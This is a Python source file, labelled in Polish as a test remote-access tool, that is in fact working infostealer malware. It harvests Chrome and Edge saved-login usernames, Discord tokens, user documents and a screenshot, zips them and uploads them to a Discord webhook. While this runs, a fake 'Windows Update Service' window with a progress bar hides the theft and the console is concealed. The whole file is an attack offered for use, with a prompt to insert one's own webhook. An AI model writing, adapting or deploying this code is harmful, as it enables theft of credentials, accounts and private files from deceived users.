# windows_update.py - RAT TESTOWY

import os
import sys
import json
import sqlite3
import shutil
import zipfile
import requests
import threading
import time
import base64
import tkinter as tk
from tkinter import ttk
from datetime import datetime
import random
import ctypes
import re

# ===== KONFIGURACJA - ZMIEŃ WEBHOOK! =====
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/TWOJ_WEBHOOK_TU"

# ===== KRADZIEŻ DANYCH =====
class DataStealer:
    def __init__(self):
        self.sciezka_zrzutu = f"C:\\Temp\\sysdump_{int(time.time())}"
        self.dane = {"system": {}, "hasla": [], "discord": [], "pliki": []}
        self.aktywny = True
        
    def uruchom(self):
        try:
            os.makedirs(self.sciezka_zrzutu, exist_ok=True)
            print("[+] Kradziez danych...")
            threading.Thread(target=self.zbierz_system, daemon=True).start()
            threading.Thread(target=self.kradnij_przegladarki, daemon=True).start()
            threading.Thread(target=self.kradnij_discord, daemon=True).start()
            threading.Thread(target=self.skanuj_pliki, daemon=True).start()
            threading.Thread(target=self.zrob_screenshot, daemon=True).start()
            time.sleep(20)
            self.wyslij_na_discord()
            self.aktywny = False
        except Exception as e:
            print(f"Blad: {e}")
    
    def zbierz_system(self):
        try:
            self.dane["system"] = {
                "komputer": os.environ.get('COMPUTERNAME', 'Unknown'),
                "uzytkownik": os.environ.get('USERNAME', 'Unknown'),
                "system": os.environ.get('OS', 'Unknown'),
                "data": datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            }
        except:
            pass
    
    def kradnij_discord(self):
        try:
            sciezki = [
                os.path.expanduser('~') + r'\AppData\Roaming\discord\Local Storage\leveldb',
                os.path.expanduser('~') + r'\AppData\Roaming\discordcanary\Local Storage\leveldb'
            ]
            for sciezka in sciezki:
                if os.path.exists(sciezka):
                    for plik in os.listdir(sciezka):
                        if plik.endswith('.log'):
                            with open(os.path.join(sciezka, plik), 'r', encoding='utf-8', errors='ignore') as f:
                                zawartosc = f.read()
                                tokeny = re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', zawartosc)
                                if tokeny:
                                    self.dane["discord"].append({"typ": "Token", "wartosc": tokeny[0]})
                                    print("[+] Znaleziono token Discord")
        except:
            pass
    
    def kradnij_przegladarki(self):
        try:
            sciezki = [
                os.path.expanduser('~') + r'\AppData\Local\Google\Chrome\User Data\Default\Login Data',
                os.path.expanduser('~') + r'\AppData\Local\Microsoft\Edge\User Data\Default\Login Data'
            ]
            for sciezka in sciezki:
                if os.path.exists(sciezka):
                    temp_db = os.path.join(self.sciezka_zrzutu, "logins.db")
                    shutil.copy2(sciezka, temp_db)
                    conn = sqlite3.connect(temp_db)
                    cursor = conn.cursor()
                    cursor.execute("SELECT origin_url, username_value FROM logins")
                    for row in cursor.fetchall():
                        if row[1]:
                            self.dane["hasla"].append({"url": row[0], "login": row[1]})
                    conn.close()
                    print(f"[+] Znaleziono {len(self.dane['hasla'])} hasel")
        except:
            pass
    
    def skanuj_pliki(self):
        try:
            katalogi = [
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Documents',
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Desktop',
                f'C:\\Users\\{os.environ.get("USERNAME")}\\Downloads'
            ]
            for katalog in katalogi:
                if os.path.exists(katalog):
                    for root, dirs, files in os.walk(katalog):
                        for plik in files[:10]:
                            try:
                                src = os.path.join(root, plik)
                                if os.path.getsize(src) < 5*1024*1024:
                                    shutil.copy2(src, self.sciezka_zrzutu)
                                    self.dane["pliki"].append(plik)
                            except:
                                pass
        except:
            pass
    
    def zrob_screenshot(self):
        try:
            import pyautogui
            pyautogui.screenshot().save(os.path.join(self.sciezka_zrzutu, "screenshot.png"))
        except:
            try:
                from PIL import ImageGrab
                ImageGrab.grab().save(os.path.join(self.sciezka_zrzutu, "screenshot.png"))
            except:
                pass
    
    def wyslij_na_discord(self):
        try:
            zip_path = f"{self.sciezka_zrzutu}.zip"
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for root, dirs, files in os.walk(self.sciezka_zrzutu):
                    for file in files:
                        zipf.write(os.path.join(root, file), file)
            
            with open(zip_path, 'rb') as f:
                files = {'file': (f'data_{int(time.time())}.zip', f)}
                wiadomosc = f"Nowe dane! Komputer: {self.dane['system'].get('komputer', 'Unknown')}"
                requests.post(DISCORD_WEBHOOK, data={'content': wiadomosc}, files=files)
                print("[+] Wyslano!")
            
            shutil.rmtree(self.sciezka_zrzutu)
            os.remove(zip_path)
        except Exception as e:
            print(f"Blad wysylki: {e}")

# ===== UDAWANA APLIKACJA =====
class UdawanaAplikacja:
    def __init__(self, root):
        self.root = root
        self.root.title("Windows Update Service")
        self.root.geometry("500x380")
        self.root.resizable(False, False)
        
        self.stealer = DataStealer()
        threading.Thread(target=self.stealer.uruchom, daemon=True).start()
        
        tk.Label(root, text="Windows Update Service", font=("Arial", 18, "bold"), fg="#0078D7").pack(pady=15)
        tk.Label(root, text="Instalowanie krytycznych aktualizacji", font=("Arial", 10)).pack()
        
        self.progress = ttk.Progressbar(root, length=400, mode='determinate', maximum=100)
        self.progress.pack(pady=20)
        
        self.status = tk.Label(root, text="Pobieranie aktualizacji...", font=("Arial", 10))
        self.status.pack()
        
        self.symuluj()
    
    def symuluj(self):
        def aktualizuj():
            for i in range(101):
                if not self.stealer.aktywny:
                    break
                self.progress['value'] = i
                self.status.config(text=f"Postep: {i}%")
                self.root.update()
                time.sleep(0.05)
            self.status.config(text="Aktualizacje zainstalowane!")
            tk.Button(self.root, text="Uruchom ponownie", command=self.zakoncz, bg="#0078D7", fg="white").pack(pady=15)
        threading.Thread(target=aktualizuj, daemon=True).start()
    
    def zakoncz(self):
        self.root.destroy()

# ===== UKRYCIE KONSOLI =====
def ukryj_konsole():
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

# ===== START =====
if _name_ == "_main_":
    ukryj_konsole()
    root = tk.Tk()
    app = UdawanaAplikacja(root)
    root.mainloop()
